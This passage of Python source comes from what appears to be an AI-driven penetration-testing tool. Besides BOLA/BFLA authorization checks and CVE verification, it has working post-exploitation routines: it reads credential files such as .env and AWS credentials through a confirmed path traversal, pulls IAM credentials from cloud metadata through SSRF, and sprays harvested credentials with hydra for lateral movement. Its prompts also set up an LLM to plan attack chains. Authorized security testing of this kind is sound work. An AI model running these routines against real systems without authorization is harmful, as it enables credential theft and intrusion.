                findings=[{"title": "Potential BOLA / IDOR (object-level authorization)",
                           "severity": "medium", "owasp": "A01", "mitre": "T1190", "evidence": ev,
                           "description": "A protected endpoint returned different objects when the object id "
                                          "in the path was changed, using one authenticated session — a sign "
                                          "object-level authorization is not enforced (OWASP API1:2023 BOLA). "
                                          "Confirm the objects belong to different owners.",
                           "remediation": "Enforce per-object ownership on every request (a principal may "
                                          "access only its own objects); prefer unguessable ids and deny "
                                          "cross-tenant access."}],
                phase="exploit"))
    return out


# A spec path that names a privileged / administrative function. A low-privilege
# account reaching one of these is function-level authorization broken (BFLA).
_API_PRIV = re.compile(
    r"(?i)(?:^|/)(admin|administrator|administration|manage|management|internal|"
    r"config|configuration|settings|roles?|permissions?|users?|accounts?|members?|"
    r"system|audit|billing|invoices?)(?:/|$)")


def _api_bola_diff(base, authed_a, authed_b, ops) -> list[AttemptRec]:
    """Differential BOLA (OWASP API1), the high-confidence two-account test: on a
    protected single-id endpoint, enumerate ids with BOTH accounts. When an id
    returns the SAME owner-identifying object (carrying an email) to two distinct
    accounts, one of them is reading an object it does not own — confirmed
    cross-account access, not the single-account 'potential' proxy. The endpoint
    must also prove it IS per-principal (some id differs between the accounts), so
    a shared public resource is not mis-flagged. Benign: GET reads only."""
    out: list[AttemptRec] = []
    checked = 0
    for method, path, secured in ops:
        if checked >= 10:
            break
        if method != "GET" or not secured:
            continue
        params = re.findall(r"\{([^{}/]+)\}", path)
        if len(params) != 1 or not _API_ID_PARAM.search(params[0]):
            continue
        checked += 1
        per_principal = False   # some id returns different bodies to A vs B
        shared = None           # (oid, body) an owner-object both accounts read
        for oid in ("1", "2", "3", "4", "99999"):
            cpath = path.replace("{" + params[0] + "}", oid)
            if "{" in cpath:
                continue
            try:
                ra = authed_a.get(base + cpath)
                rb = authed_b.get(base + cpath)
            except Exception:
                continue
            ba = (ra.text or "")[:6000] if ra.status_code == 200 else None
            bb = (rb.text or "")[:6000] if rb.status_code == 200 else None
            if ba is not None and bb is not None:
                if ba != bb:
                    per_principal = True
                elif shared is None and _API_EMAIL.search(ba):
                    shared = (oid, ba)
        if shared is not None and per_principal:
            oid, body = shared
            email = _API_EMAIL.search(body).group(0)   # present: shared is set only on a match
            cpath = path.replace("{" + params[0] + "}", oid)
            ev = (f"GET {cpath} returns the SAME owner object (contains {email}) to two "
                  f"different accounts — the low-privilege account read another principal's object")
            out.append(AttemptRec(
                "api-bola-confirmed", "Read another account's object across two sessions (differential BOLA)",
                [StepRec("request", f"GET {base + cpath}  (account A and account B)",
                         body[:400], "two authenticated accounts return the identical owner object")],
                True, 0.9, evidence=ev,
                findings=[{"title": "Broken Object Level Authorization (BOLA) — confirmed cross-account",
                           "severity": "high", "owasp": "A01", "mitre": "T1190", "evidence": ev,
                           "description": "On a per-principal endpoint, the same object (carrying owner PII) was "
                                          "returned to two different authenticated accounts — object-level "
                                          "authorization is not enforced (OWASP API1:2023 BOLA). Confirmed with a "
                                          "second low-privilege account, not inferred from one session.",
                           "remediation": "Authorize every object access against the caller's identity server-side "
                                          "(a principal may read only its own objects); never trust an id supplied "
                                          "by the client as proof of ownership."}],
                phase="exploit"))
    return out


def _api_bfla(base, authed_b, ops) -> list[AttemptRec]:
    """BFLA audit (OWASP API5): using the SECOND, low-privilege account, reach API
    operations whose path names a privileged/administrative function. A success
    means function-level authorization is not enforced — a low-priv principal can
    invoke a privileged function. Benign by default: GET reads only (state-changing
    method escalation is a gated follow-up). Bounded."""
    out: list[AttemptRec] = []
    checked, seen = 0, set()
    for method, path, _secured in ops:
        if checked >= 12:
            break
        if method != "GET" or not _API_PRIV.search(path):
            continue
        concrete = _api_concrete_path(path)
        if concrete is None or concrete in seen:
            continue
        seen.add(concrete)
        checked += 1
        try:
            r = authed_b.get(base + concrete)
        except Exception:
            continue
        if r.status_code not in (200, 201):
            continue
        ev = f"GET {concrete} → HTTP {r.status_code} as the low-privilege account (privileged function reachable)"
        out.append(AttemptRec(
            "api-bfla", "Reach a privileged API function as a low-privilege account",
            [StepRec("request", f"GET {base + concrete}  (low-privilege account)", (r.text or "")[:400],
                     "the path names an administrative/privileged function")],
            True, 0.8, evidence=ev,
            findings=[{"title": "Broken Function Level Authorization (BFLA)",
                       "severity": "high", "owasp": "A01", "mitre": "T1190", "evidence": ev,
                       "description": "A low-privilege account reached an API operation whose path names a "
                                      "privileged/administrative function — function-level authorization is not "
                                      "enforced (OWASP API5:2023). A regular user can invoke privileged functions.",
                       "remediation": "Enforce role/permission checks server-side on every privileged operation; "
                                      "deny by default and grant by explicit role, never by path obscurity or the "
                                      "UI hiding the control."}],
            phase="exploit"))
    return out


def _web_probe_attempts(url, lang="en", cookies="", authz="", allow_internal=False) -> list[AttemptRec]:
    """Run the in-process web probes (OWASP) against the URL as part of exploit phase."""
    from . import translations, policy
    out = []
    web = [p for p in all_probes() if getattr(p, "category", "") == "web"]
    # Tier gate (previously ABSENT on this path): these probes send real
    # exploitation payloads, so a lowered ceiling must withhold them exactly like
    # an external exploit tool. Scope is already enforced by the access.client
    # request hook; the action-tier ceiling was not — this closes that hole.
    maxt = policy.max_tier()
    allowed = []
    for p in web:
        tier = policy.probe_tier(p.id)
        if policy.allowed(tier, maxt):
            allowed.append(p)
            continue
        if lang == "zh":
            note = (f"策略限制：探针 {p.name} 属 “{tier}” 动作层，本次运行上限为 “{maxt}”，"
                    "未执行（非漏洞缺失，不能视为无问题）。")
        else:
            note = (f"policy-gated: probe '{p.id}' is action tier '{tier}', this run's ceiling is "
                    f"'{maxt}' — not executed (absence of a finding here is NOT a clean result).")
        out.append(AttemptRec(p.id, p.objective or f"Run {p.id}",
                              [StepRec("note", f"{p.id} (policy-gated)", note, f"exploit: {p.id}")],
                              False, 0.0, rationale=note, phase="exploit"))
    if not allowed:
        return out                       # nothing permitted → never open a socket
    hdrs = {"User-Agent": "Dagger-AI/operator"}
    if cookies:
        hdrs["Cookie"] = cookies
    if authz:
        hdrs["Authorization"] = authz
    try:
        http = access.client(url, allow_internal, timeout=config.REQUEST_TIMEOUT, follow_redirects=True,
                            headers=hdrs)
    except Exception:
        return out
    try:
        for p in allowed:
            try:
                recs = p.execute(url, http)
            except Exception as e:  # noqa: BLE001
                continue
            pname = translations.PROBE_ZH.get(p.id, (p.name, ""))[0] if lang == "zh" else p.name
            for a in recs:
                a.phase = "exploit"
                if a.success:
                    a.findings = [{
                        "title": f"{p.name}", "severity": p.severity, "owasp": p.owasp,
                        "mitre": p.mitre, "evidence": a.evidence,
                        "description": p.description, "remediation": p.remediation,
                    }]
                if lang == "zh":   # localize the conclusion shown in the UI
                    # Keep the probe's own specific, evidence-based rationale — only
                    # PREPEND the localized headline, never discard the detail (it was
                    # silently dropped before, losing the "why it matters" explanation
                    # that English-mode users kept).
                    detail = (a.rationale or "").strip()
                    if a.success:
                        verb = "检测到" if p.severity == "info" else "确认漏洞"
                        head = f"{verb}：{pname}（详见证据）。"
                    else:
                        head = f"未发现 {pname} 问题。"
                    a.rationale = head + (f" {detail}" if detail and detail != head else "")
                out.append(a)
    finally:
        http.close()
    return out


_CVE_RE = re.compile(r"CVE-\d{4}-\d{3,7}", re.I)


def _discovered_cves(attempts) -> dict:
    """Every CVE id surfaced so far (from nuclei, banners, any probe finding),
    mapped to the finding that mentioned it."""
    found: dict[str, dict] = {}
    for a in attempts:
        for f in (getattr(a, "findings", None) or []):
            blob = " ".join(str(f.get(k, "")) for k in ("title", "evidence", "description"))
            for cid in _CVE_RE.findall(blob):
                found.setdefault(cid.upper(), f)
    return found


def _cve_confirmed(attempts, cve) -> bool:
    """True only if an active probe (hands-on HTTP PoC) already confirmed this
    CVE — a scanner/tool signature match (role="tool") does not count, since
    that is exactly what we want to verify."""
    for a in attempts:
        if not getattr(a, "success", False):
            continue
        roles = {getattr(s, "role", "") for s in (getattr(a, "steps", None) or [])}
        if "request" not in roles or "tool" in roles:
            continue  # not a hands-on probe attempt
        for f in (getattr(a, "findings", None) or []):
            if cve in (str(f.get("title", "")) + str(f.get("evidence", ""))).upper():
                return True
    return False


def _credential_propagation(host, attempts, allow_internal, lang="en") -> list[AttemptRec]:
    """Lateral movement: spray every credential harvested this engagement against
    the discovered auth services it has NOT yet been tried on (the world model's
    untried_sprays). A validated reuse is confirmed lateral movement — the step
    that turns a pile of independent findings into an attack path.

    Bounded: capped services, and hydra itself stays low-parallelism / stop-on-
    first-hit, so this is a reuse check, not a cracker."""
    from .world import WorldModel
    from . import policy
    wm = WorldModel.from_attempts(attempts, host)
    sprays = wm.untried_sprays()
    if not sprays:
        return []
    if not policy.allowed("exploit", policy.max_tier()):
        res = {"tool": "hydra", "available": True, "gated": True, "findings": [], "stdout": "",
               "command": "credential spray (policy-gated)", "duration_ms": 0,
               "observations": [f"policy-gated: credential spray needs the 'exploit' tier; this "
                                f"run's ceiling is '{policy.max_tier()}' — {len(sprays)} spray(s) withheld"]}
        return [_attempt_from_tool("lateral_credspray", "exploit", res, lang)]
    by_service: dict[tuple, list] = {}
    for cred, svc in sprays:
        by_service.setdefault((svc.host, svc.port, svc.name), []).append([cred.username, cred.secret])
    out: list[AttemptRec] = []
    for (shost, port, _name), creds in list(by_service.items())[:5]:
        res = _gated_run("hydra", shost or host,
                               options={"port": port, "credentials": creds[:60]},
                               allow_internal=allow_internal)
        _annotate_attack_path(res, wm, lang)
        out.append(_attempt_from_tool("lateral_credspray", "exploit", res, lang))
    return out


def _annotate_attack_path(res, wm, lang="en"):
    """Impact proof: attach the chain to each confirmed credential-reuse finding
    — which earlier finding leaked the credential that just produced lateral
    movement. This turns the finding into evidence of the attack PATH (how the
    foothold was reached), not just the point. Mutates the result's findings."""
    zh = lang == "zh"
    for f in (res.get("findings") or []):
        parts = str(f.get("evidence", "") or "").split()
        tok = parts[-1] if parts else ""
        if ":" not in tok:
            continue
        user, _, secret = tok.partition(":")
        cred = wm.find_credential(user, secret)
        origin = (cred.origin if cred else "") or ""
        if not origin or origin == f.get("title"):
            continue
        chain = (f"攻击链:{origin} → 凭据 {user} → 在此服务复用(横向移动)。"
                 if zh else
                 f"Attack path: {origin} → credential '{user}' → reused here (lateral movement).")
        f["description"] = (chain + " " + (f.get("description") or "")).strip()


# Post-exploitation file targets pulled through a CONFIRMED path traversal — the
# concrete impact beyond the single /etc/passwd proof. World-readable files plus
# the config/.env/cloud-cred locations that most often carry DSNs and API keys.
# Relative (no leading slash): substituted after the traversal's proven escape.
_POSTEX_FILES = [
    "etc/hosts", "proc/self/environ", "var/www/html/.env", "var/www/.env",
    "app/.env", "var/www/html/config.php", "var/www/html/wp-config.php",
    "etc/mysql/my.cnf", "root/.aws/credentials",
]
# Internal metadata endpoints pulled through a CONFIRMED SSRF. The demo exposes
# an AWS-style metadata service on loopback; real engagements hit 169.254.169.254.
_SSRF_META = [
    "http://127.0.0.1:9010/latest/meta-data/iam/security-credentials/",
    "http://169.254.169.254/latest/meta-data/iam/security-credentials/",
    "http://169.254.169.254/latest/user-data",
]


def _confirmed_vector_url(a):
    """Recover the proven request URL from a confirmed attempt — the last GET/POST
    step that fired (for traversal the winning file read is the last step; for the
    SSRF in-band check it is the only step)."""
    for st in reversed(getattr(a, "steps", None) or []):
        p = (getattr(st, "prompt", "") or "").strip()
        if p.startswith("GET ") or p.startswith("POST "):
            u = p.split(None, 1)[1].splitlines()[0].strip()
            if u.startswith("http"):
                return u
    return None


def _postex_rec(technique, title, req_url, body, secrets, owasp, mitre, note, remediation):
    """Build an impact-forensics attempt. The response body goes into the step so
    the downstream world model chain-harvests any secrets it carries."""
    sev = "critical" if secrets else "high"
    ev = note
    if secrets:
        ev += " — exposes " + "; ".join(secrets[:4])
    desc = (f"A confirmed vector was re-fired to obtain {title.lower()}, proving impact beyond the "
            f"initial proof" + (" — including content that exposes credentials/secrets." if secrets else "."))
    return AttemptRec(
        technique, f"Post-exploitation: {title}",
        [StepRec("request", f"GET {req_url}", (body or "")[:1500],
                 "active vector refire — pull high-value content for impact evidence")],
        True, 1.0, evidence=ev,
        findings=[{"title": "Post-exploitation impact: " + title, "severity": sev,
                   "owasp": owasp, "mitre": mitre, "evidence": ev, "description": desc,
                   "remediation": remediation}],
        phase="exploit")


def _refire_traversal(http, working_url, lang="en") -> list[AttemptRec]:
    """Re-fire a confirmed path traversal to read additional high-value files."""
    from . import world
    out: list[AttemptRec] = []
    i = working_url.rfind("etc/passwd")
    if i < 0:
        return out
    prefix = working_url[:i]   # the proven escape sequence, up to the filename
    base_body = None           # a 200 on a non-existent path = unreliable server
    try:
        br = http.get(prefix + "dagger-nope-should-not-exist")
        if br.status_code == 200:
            base_body = br.text or ""
    except Exception:
        base_body = None
    pulled = 0
    for rel in _POSTEX_FILES:
        if pulled >= 6:
            break
        try:
            r = http.get(prefix + rel)
        except Exception:
            continue
        if r.status_code != 200:
            continue
        body = r.text or ""
        if not body.strip() or (base_body is not None and body == base_body):
            continue
        pulled += 1
        out.append(_postex_rec(
            "postexploit-file-read", f"arbitrary file read (/{rel})",
            prefix + rel, body, world.secrets_in(body), "A05", "T1190",
            f"Read /{rel} via the confirmed traversal ({len(body)} bytes)",
            "Patch the traversal (see the original finding); rotate any secret the exposed "
            "files held; deny the web user filesystem access outside the document root."))
    return out


def _refire_ssrf(http, working_url, lang="en") -> list[AttemptRec]:
    """Re-fire a confirmed SSRF to pull cloud-metadata / credential endpoints."""
    from urllib.parse import urlsplit, parse_qs, urlencode, urlunsplit
    from . import world
    out: list[AttemptRec] = []
    parts = urlsplit(working_url)
    qs = parse_qs(parts.query)
    key = next((k for k in qs if k.lower() in ("url", "uri", "target", "dest", "u", "path", "next")), None)
    if key is None:
        return out
    pulled = 0
    for meta in _SSRF_META:
        if pulled >= 3:
            break
        newq = dict(qs)
        newq[key] = [meta]
        u = urlunsplit((parts.scheme, parts.netloc, parts.path, urlencode(newq, doseq=True), ""))
        try:
            r = http.get(u)
        except Exception:
            continue
        if r.status_code != 200:
            continue
        body = r.text or ""
        secrets = world.secrets_in(body)
        if not secrets and not re.search(r"(AccessKeyId|SecretAccessKey|\bToken\b|aws_secret)", body, re.I):
            continue
        pulled += 1
        out.append(_postex_rec(
            "postexploit-ssrf-metadata", f"cloud metadata fetch ({meta})",
            u, body, secrets, "A10", "T1552",
            f"SSRF re-fired to fetch {meta} → returned credential material ({len(body)} bytes)",
            "Patch the SSRF (allow-list outbound hosts, block link-local/metadata ranges); "
            "rotate any exposed cloud credentials; require IMDSv2."))
    return out


def _postexploit_harvest(url, attempts, allow_internal, lang="en") -> list[AttemptRec]:
    """Active vector refire + impact forensics. For a vuln ALREADY confirmed this
    engagement, re-fire the proven vector to pull additional files/metadata — the
    concrete impact — and surface each as an evidence artifact. The harvested
    content lands in the returned attempts' steps, so the downstream world model
    chain-harvests any credentials/secrets it exposes, feeding the spray step.

    Gated at exploit tier: at lower tiers the single benign proof stands alone,
    since this reads further (secret-bearing) files rather than one safe file."""
    from . import policy
    if not policy.allowed("exploit", policy.max_tier()):
        return []
    out: list[AttemptRec] = []
    try:
        http = access.client(url, allow_internal, timeout=config.REQUEST_TIMEOUT,
                             follow_redirects=True, headers={"User-Agent": "Dagger-AI/operator"})
    except Exception:
        return out
    handlers = {"encoded-traversal": _refire_traversal, "internal-metadata-fetch": _refire_ssrf}
    done = set()
    for a in attempts or []:
        if not getattr(a, "success", False):
            continue
        tech = getattr(a, "technique", "") or ""
        fn = handlers.get(tech)
        if fn is None or tech in done:
            continue
        vec = _confirmed_vector_url(a)
        if vec is None:
            continue
        done.add(tech)   # one refire per vector class per engagement
        out += fn(http, vec, lang)
    return out


def _exploit_verification(url, attempts, lang="en", cookies="", authz="", allow_internal=False) -> list[AttemptRec]:
    """Discovery-driven verification: for EVERY vulnerability discovered (not
    just PHP), try to actively confirm it. A scanner-flagged CVE with a benign
    verifier is exercised hands-on; one without is flagged for manual work so
    nothing is silently taken on a signature alone. All payloads stay benign."""
    from .probes import base as pbase
    from . import policy
    zh = lang == "zh"
    cves = _discovered_cves(attempts)
    if not cves:
        return []
    if not policy.allowed("exploit", policy.max_tier()):
        note = (f"policy-gated: actively confirming {len(cves)} discovered CVE(s) needs the "
                f"'exploit' tier; this run's ceiling is '{policy.max_tier()}' — left for manual review")
        return [AttemptRec("exploit-verification", f"Confirm discovered CVEs ({'/'.join(sorted(cves)[:3])})",
                           [StepRec("tool", "exploit verification (policy-gated)", note, "exploit")],
                           False, 0.0, rationale=note, phase="exploit")]
    out: list[AttemptRec] = []
    hdrs = {"User-Agent": "Dagger-AI/operator"}
    if cookies:
        hdrs["Cookie"] = cookies
    if authz:
        hdrs["Authorization"] = authz
    try:
        http = access.client(url, allow_internal, timeout=config.REQUEST_TIMEOUT, follow_redirects=True,
                            headers=hdrs)
    except Exception:
        return out
    try:
        for cve, finding in sorted(cves.items()):
            probe = pbase.verifier_for(cve)
            obj = (f"验证 {cve} 是否可被利用" if zh else f"Verify whether {cve} is exploitable")
            if _cve_confirmed(attempts, cve):
                # Already proven hands-on earlier in this run — record the consolidation.
                note = (f"{cve} 已通过内置探针主动验证（见上方证据）。" if zh
                        else f"{cve} already confirmed exploitable by an active probe (evidence above).")
                out.append(AttemptRec(f"verify:{cve}", obj,
                                      [StepRec("note", cve, note, "auto-verify")],
                                      True, 1.0, str(finding.get("evidence", ""))[:200], note,
                                      phase="exploit"))
                continue
            if probe is not None:
                try:
                    recs = probe.execute(url, http)
                except Exception:
                    recs = []
                for a in recs:
                    a.phase = "exploit"
                    a.technique = f"verify:{cve}"
                    a.objective = obj
                    if a.success:
                        a.findings = [{
                            "title": probe.name, "severity": probe.severity, "owasp": probe.owasp,
                            "mitre": probe.mitre, "evidence": a.evidence,
                            "description": probe.description, "remediation": probe.remediation,
                        }]
                        a.rationale = (f"主动验证确认 {cve} 可被利用（良性 PoC，见证据）。" if zh
                                       else f"Active check confirmed {cve} is exploitable (benign PoC — see evidence).")
                    else:
                        a.rationale = (f"主动验证未能复现 {cve}（扫描器告警可能为误报或目标已缓解）。" if zh
                                       else f"Active check could not reproduce {cve} "
                                            "(scanner alert may be a false positive, or the target is mitigated).")
                    out.append(a)
            else:
                # Discovered by a scanner but we have no hands-on verifier for it.
                note = (f"扫描器发现 {cve}，但暂无内置主动验证；已标记需人工确认利用，不仅凭签名下结论。" if zh
                        else f"{cve} was flagged by a scanner but has no built-in active verifier; "
                             "flagged for manual exploitation rather than trusted on signature alone.")
                out.append(AttemptRec(f"verify:{cve}", obj,
                                      [StepRec("note", cve, note, "auto-verify")],
                                      False, 0.0, str(finding.get("evidence", ""))[:200], note,
                                      phase="exploit"))
    finally:
        http.close()
    return out


# -------------------------------------------------------------- LLM glue
# Shared expert persona — a CREST-certified senior pentester's mindset: thinks
# in attack chains and business impact, separates real exploitable issues from
# noise, evidence-driven, never overstates confidence.
_EXPERT = (untrusted.BOUNDARY_RULE +
           "You are a CREST-certified (CCT APP & INF) senior penetration tester with 15+ years of "
           "hands-on experience, working to the OWASP Testing Guide and PTES. You reason in attack "
           "chains and business impact, distinguish genuinely exploitable issues from noise, cite "
           "concrete evidence, and never overstate confidence. This is an AUTHORIZED, scoped engagement. ")

# Shared formatting rule: the console renders these texts in several places, some
# of which show them verbatim, so raw markdown (**, #, backticks) leaks as noise.
# Keep the model to clean plain text everywhere it writes for the UI.
_PLAIN = ("FORMAT: plain text only. Do NOT use markdown — no ** or __ for bold, no # headings, no "
          "backticks, no tables. Plain sentences, numbered points and simple '- ' bullets are fine.")

# The plan/re-plan ARE rendered as a document in the console (headings become real
# headings; the live feed strips the markers), so they may use '## ' section
# headings and '- ' bullets for scannable hierarchy — but no bold/backticks/tables.
_PLAN_FMT = ("FORMAT: start each section with a '## ' heading (e.g. '## 1. Attack surface'). "
             "Under each heading use tight prose or simple '- ' bullets. Keep it scannable, not a wall of "
             "text. Do NOT use ** or __ for bold, no backticks, no tables, no nested sub-numbering.")

_PLAN_SYS = (_EXPERT +
    "Produce the ENGAGEMENT ATTACK PLAN a lead tester writes before touching the target — a real plan, "
    "not a generic methodology recital. Plan over the FULL arsenal: both the integrated capability "
    "catalog you are given AND the external tools a senior tester reaches for (e.g. Burp Suite, sqlmap, "
    "Metasploit, Hydra, ffuf, CrackMapExec, BloodHound, a hand-written PoC) — name an external tool where "
    "it is the right instrument and mark it (external). Ground EVERY decision in the PRIOR INTELLIGENCE: "
    "cite the specific observed port / service / version / component / CVE / WAF / path / finding that "
    "drives it, and do NOT plan to re-discover what is already known. Be concrete to THIS target; a plan "
    "that would read the same for any host is a failure.\n"
    "Cover these six sections in order, each introduced by its '## ' heading — section 2 is PTES "
    "Threat Modeling and is a DISTINCT deliverable from section 3's technical ranking; do not merge them:\n"
    "## 1. Attack surface — what the intel establishes: exposed services, tech stack, auth/trust "
    "boundaries, the most exposed entry points.\n"
    "## 2. Threat model — the business ASSET VALUE at stake here (what data/function this target holds "
    "and why it matters), the realistic THREAT AGENTS (opportunistic scanner vs. targeted attacker vs. "
    "insider) and their likely capability/motivation against this specific target, and which asset is "
    "the highest-value target for each agent type.\n"
    "## 3. Prioritised attack paths — RANKED by (likelihood exploitable x business impact from section 2). "
    "For each: the hypothesis, the exact evidence it rests on, the capability/tool that proves it, and "
    "what confirms or kills it.\n"
    "## 4. Attack chains — how weaknesses combine to escalate (initial access -> foothold -> privilege / "
    "data / impact) and the realistic worst case.\n"
    "## 5. Phased execution — recon -> fingerprint -> discovery -> vuln -> exploit: which capabilities you "
    "LEAD with, and what you deliberately skip because the intel answers it.\n"
    "## 6. Pivot & stop criteria — the observations that would change the plan, and what 'done' looks like.\n"
    "Be tight — aim for <=380 words total, a few bullets per section, no filler. No preamble, no sign-off. "
    + _PLAN_FMT)
_SUM_SYS = (_EXPERT + "Write the executive summary: the overall risk posture, the most critical "
            "issues, any realistic ATTACK CHAIN leading to high impact, and the top remediation "
            "priorities in order. If a POST-EXPLOITATION IMPACT ASSESSMENT is given, it is the realised "
            "business impact of the foothold already proven — lead with it, don't just restate finding "
            "titles. Clear for management, precise for engineers. <=180 words. No preamble. "
            + _PLAIN)


def _plan(client, url, host, chosen, lang="en", prior_profile=""):
    if client.online:
        catalog = _capability_catalog(chosen)
        intel = (prior_profile or "").strip()
        user = (f"Target: {url} (host {host})\n\n"
                f"Capability catalog (phase → modules you may use):\n{catalog}\n")
        if intel:
            user += ("\nPRIOR INTELLIGENCE on this target (accumulated from earlier scans — "
                     "plan from this, don't re-discover what is already known):\n"
                     + untrusted.wrap(intel, "prior intelligence") + "\n")
        else:
            user += "\nPRIOR INTELLIGENCE: none — this is a first look at the target.\n"
        out = client.complete(_PLAN_SYS + _lang_suffix(lang), user,
                              temperature=ANALYTIC_TEMP, max_tokens=4096)
        if out.strip():
            return out.strip()
    phases = " → ".join(dict.fromkeys(MODULES[m][0] for m in chosen))
    if lang == "zh":
        return ("默认剧本（离线引擎）。阶段：" + phases +
                "。侦察阶段摸清对外暴露的服务；指纹识别确定技术栈；内容发现找出隐藏路径；"
                "漏洞扫描匹配已知问题；利用阶段验证高影响发现（SQL 注入、OWASP Web）。"
                "所有运行都受步数预算与授权门限的约束。")
    return ("Default playbook (offline engine). Phases: " + phases +
            ". Recon maps exposed services; fingerprint identifies the stack; discovery finds hidden "
            "paths; the vulnerability scan matches known issues; exploit validates high-impact findings "
            "(SQLi, OWASP web). All runs are bounded by the step budget and the authorization gate.")


def _summary(client, host, attempts, lang="en", impact=""):
    allf = [f for a in attempts for f in a.findings]
    # Coverage gap: checks that did NOT complete because our tooling failed
    # (tool-runner offline/error, or a tool timed out/crashed). Their surface is
    # UNTESTED — the summary must say so, never imply those areas are clean.
    errored = sorted({getattr(a, "technique", "") or "a tool"
                      for a in attempts if getattr(a, "errored", False)})
    gap_en = ("" if not errored else
              f"\n\n⚠ COVERAGE GAP: {len(errored)} check(s) did NOT complete because the tool-runner "
              f"was offline or a tool errored ({', '.join(errored[:8])}). Those areas are UNTESTED — do "
              "NOT state or imply they are clean; recommend re-running once the tool-runner is healthy.")
    gap_zh = ("" if not errored else
              f"\n\n⚠ 覆盖缺口：有 {len(errored)} 项检测因工具运行器离线或工具出错而未完成"
              f"（{', '.join(errored[:8])}）。这些面未经测试——不得表述或暗示其无问题，建议工具运行器恢复后重跑。")
    if client.online and allf:
        brief = "\n".join(f"- [{f.get('severity')}] {f.get('title')} ({f.get('owasp','')})" for f in allf[:40])
        user = f"Host: {host}\nFindings:\n{untrusted.wrap(brief, 'findings from tool output')}"
        if impact:
            user += "\n\nPOST-EXPLOITATION IMPACT ASSESSMENT (realised impact of the proven foothold):\n" \
                    + impact.strip()[:2000]
        if errored:
            user += (gap_zh if lang == "zh" else gap_en)
        out = client.complete(_SUM_SYS + _lang_suffix(lang), user,
                              temperature=ANALYTIC_TEMP, max_tokens=2048)
        if out.strip():
            return out.strip()
    if not allf:
        if errored:   # nothing found, but checks failed → NOT a clean bill of health
            return ((f"未对 {host} 确认到漏洞，但本次有检测未完成（见下）。{gap_zh}") if lang == "zh"
                    else (f"No vulnerabilities were confirmed against {host}, but some checks did not "
                          f"complete this run (see below).{gap_en}"))
        return (f"在所选模块下，未对 {host} 确认到漏洞。" if lang == "zh"
                else f"No vulnerabilities were confirmed against {host} with the selected modules.")
    bysev = {}
    for f in allf:
        bysev[f.get("severity", "info")] = bysev.get(f.get("severity", "info"), 0) + 1
    order = ["critical", "high", "medium", "low", "info"]
    line = ", ".join(f"{bysev[s]} {s}" for s in order if bysev.get(s))
    top = "; ".join(f.get("title", "") for f in allf if f.get("severity") in ("critical", "high"))[:400]
    if lang == "zh":
        return f"对 {host} 的任务确认了 {len(allf)} 项发现：{line}。优先处理：{top or '—'}。"
    return f"Engagement against {host} confirmed {len(allf)} finding(s): {line}. Priority issues: {top or '—'}."


# ============================================================ agentic loop
_VAL_SYS = (
    _EXPERT + "VALIDATE the findings: for each, judge true-positive vs. needs-manual-verification "
    "vs. likely false-positive with brief reasoning; call out any ATTACK CHAINS (how findings "
    "combine to escalate impact); and give the top remediation priorities in order. If a "
    "POST-EXPLOITATION IMPACT ASSESSMENT is given, use it as the proven escalation/lateral evidence for "
    "attack chains — don't re-speculate on impact that assessment already settled. <=170 words. No preamble. "
    + _PLAIN)


# A frontier is a SET of independent intents the planner judges can run at the
# same time — the planner/worker + intent-queue pattern, scoped to the adaptive
# loop. The planner emits the frontier; the worker pool (_run_frontier) overlaps
# the tool waits; the new evidence "wakes" the planner for the next round.
_FRONTIER_SYS = (
    _EXPERT + "You are EXECUTING the engagement attack plan, now dispatching work in PARALLEL. You are "
    "given the ATTACK PLAN you drew up, the capability catalog of modules still available, the PRIOR "
    "INTELLIGENCE on this target, and the EVIDENCE gathered so far this run. Choose a FRONTIER: the most "
    "valuable NEXT modules that are INDEPENDENT of one another — none needs another's result — so they "
    "can safely run concurrently this round. Prefer the single highest-value move; add more ONLY when "
    "they are genuinely independent and worth running now (e.g. several discovery/vuln scans of the same "
    "surface). Do NOT batch a module whose choice or target depends on another module's output — leave "
    "that for the next round, once this frontier's evidence arrives. Generally follow the kill-chain "
    "order (recon → fingerprint → discovery → vuln → exploit), pulling a deeper/targeted tool forward "
    "when evidence justifies it (a WordPress banner → cms_wpscan; a product+version → "
    "exploits_searchsploit; discovered parameters → an injection validator; exposed auth services → "
    "bruteforce_hydra for a bounded weak/default-credential check). Every module id MUST appear in the "
    "catalog, and must not already have been run. Honour the frontier budget stated below. Only answer "
    "done=true once the available high-value modules are exhausted and nothing in the evidence warrants "
    "further action. "
    'Reply ONLY with JSON: {"intents": [{"module": "<module_id>", "reason": "<one expert sentence>"}, '
    '...]} or {"done": true, "reason": "<why the engagement is complete>"}.')


def _plan_frontier(client, url, host, remaining, ran, attempts=None, prior_profile="", plan="",
                   decisions=None, max_n=4) -> dict:
    """Planner: from the live evidence, emit the next FRONTIER of independent
    intents to run in parallel (or done=true): the live evidence, the plan, the
    working memory of recent decisions, and prior intel — returning a SET rather
    than a single pick. Runs on the fast model."""
    catalog = _capability_catalog(remaining)
    ran_txt = "\n".join(f"  - {m}: {n} finding(s)" for m, n in ran) or "  (nothing run yet)"
    intel = (prior_profile or "").strip()
    digest = untrusted.wrap(_evidence_digest(attempts or [], host), "scan evidence")
    plan = (plan or "").strip()
    user = (f"Target: {url} (host {host})\nPhase order: {' -> '.join(PHASE_ORDER)}\n"
            f"Frontier budget: pick at most {max_n} INDEPENDENT module(s) to run in parallel this round.\n\n")
    if plan:
        user += "YOUR ATTACK PLAN for this engagement (execute it, adapt on evidence):\n" + plan[:6000] + "\n\n"
    if decisions:
        mem = "\n".join(
            f"  {i+1}. {d['mod']} — {d.get('reason','')[:160]} -> "
            f"{'FOUND ' + str(d['hits']) if d.get('hits') else 'nothing'}"
            for i, d in enumerate(decisions[-12:]))
        user += "YOUR RECENT DECISIONS (newest last — do not repeat a dead end):\n" + mem + "\n\n"
    user += (f"Modules still available (pick only from these ids):\n{catalog}\n\n"
             f"Already run this engagement:\n{ran_txt}\n\n"
             f"EVIDENCE gathered this run:\n{digest}\n")
    if intel:
        user += ("\nPRIOR INTELLIGENCE on this target (earlier scans):\n"
                 + untrusted.wrap(intel, "prior intelligence") + "\n")
    user += ("\nChoose the frontier — the independent modules to run now — or answer done=true if the "
             "plan's attack paths are exhausted and nothing in the evidence warrants further action.")
    data = client.complete_json(_FRONTIER_SYS, user)
    return data or {}


def _run_frontier(client, fast, frontier, url, host, allow_internal, cookies, authz, attempts, lang):
    """Worker pool: execute a planner frontier. The tool-bound modules' subprocess
    / network waits are OVERLAPPED through _parallel_tool_runs; attempt building,
    interpretation and emission then happen serially on the caller's thread (so
    the usage meter and the DB stay single-threaded, like the recon/discovery
    batches). `frontier` is [(mod, reason)]; returns [(mod, reason, recs, hits)]
    in kill-chain order."""
